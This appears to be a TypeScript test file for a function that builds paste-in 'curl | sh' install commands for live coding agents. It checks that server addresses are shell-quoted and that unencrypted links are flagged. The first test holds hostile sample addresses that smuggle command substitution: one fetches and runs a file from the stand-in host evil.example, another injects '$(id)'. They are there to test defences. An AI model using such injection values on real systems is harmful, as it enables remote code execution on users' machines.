import { expect, it } from "@effect/vitest";

import { liveAgentCommands } from "./liveAgents.ts";

it("keeps a server address from running as shell code in the lines people paste", () => {
  expect(liveAgentCommands("http://192.168.1.20:13773/", "code", "pi").install).toBe(
    "curl -fsSL http://192.168.1.20:13773/api/live-agents/install.sh | sh -s -- http://192.168.1.20:13773 pi",
  );
  const hostile = "http://$({curl,-so,x,evil.example};{sh,x}).evil.example:13773";
  expect(liveAgentCommands(hostile, "code", "claude").install).toBe(
    `curl -fsSL '${hostile}/api/live-agents/install.sh' | sh -s -- '${hostile}' claude`,
  );
  expect(liveAgentCommands("http://a'$(id)'.example", "code", "codex").connect).toBe(
    `!curl -fsSL 'http://a'\\''$(id)'\\''.example/api/live-agents/codex.sh' | sh -s -- 'http://a'\\''$(id)'\\''.example' code`,
  );
  const antigravity = liveAgentCommands("http://[::1]:13773", "code", "antigravity");
  expect(antigravity).toMatchObject({ install: null, connectIsMessage: true });
  expect(antigravity.connect).toMatch(
    / curl -fsSL 'http:\/\/\[::1\]:13773\/api\/live-agents\/antigravity\.sh' \| sh -s -- 'http:\/\/\[::1\]:13773' code$/,
  );
  // An unquoted [ ] is a file pattern in zsh.
  expect(liveAgentCommands("http://[::1]:13773", "code", "opencode").install).toContain(
    "sh -s -- 'http://[::1]:13773' opencode",
  );
});

it("says when the lines would travel a network unencrypted", () => {
  const unencrypted = (address: string) => liveAgentCommands(address, "code", "pi").unencrypted;
  expect(unencrypted("http://192.168.1.20:13773")).toBe(true);
  expect(unencrypted("http://server.example:13773")).toBe(true);
  expect(unencrypted("http://100.63.0.1:13773")).toBe(true);
  expect(unencrypted("http://100.128.0.1:13773")).toBe(true);
  expect(unencrypted("https://server.example")).toBe(false);
  expect(unencrypted("http://127.0.0.1:13773")).toBe(false);
  expect(unencrypted("http://localhost:13773")).toBe(false);
  expect(unencrypted("http://[::1]:13773")).toBe(false);
  expect(unencrypted("http://100.100.20.30:13773")).toBe(false);
  expect(unencrypted("http://box.tail1234.ts.net:13773")).toBe(false);
});
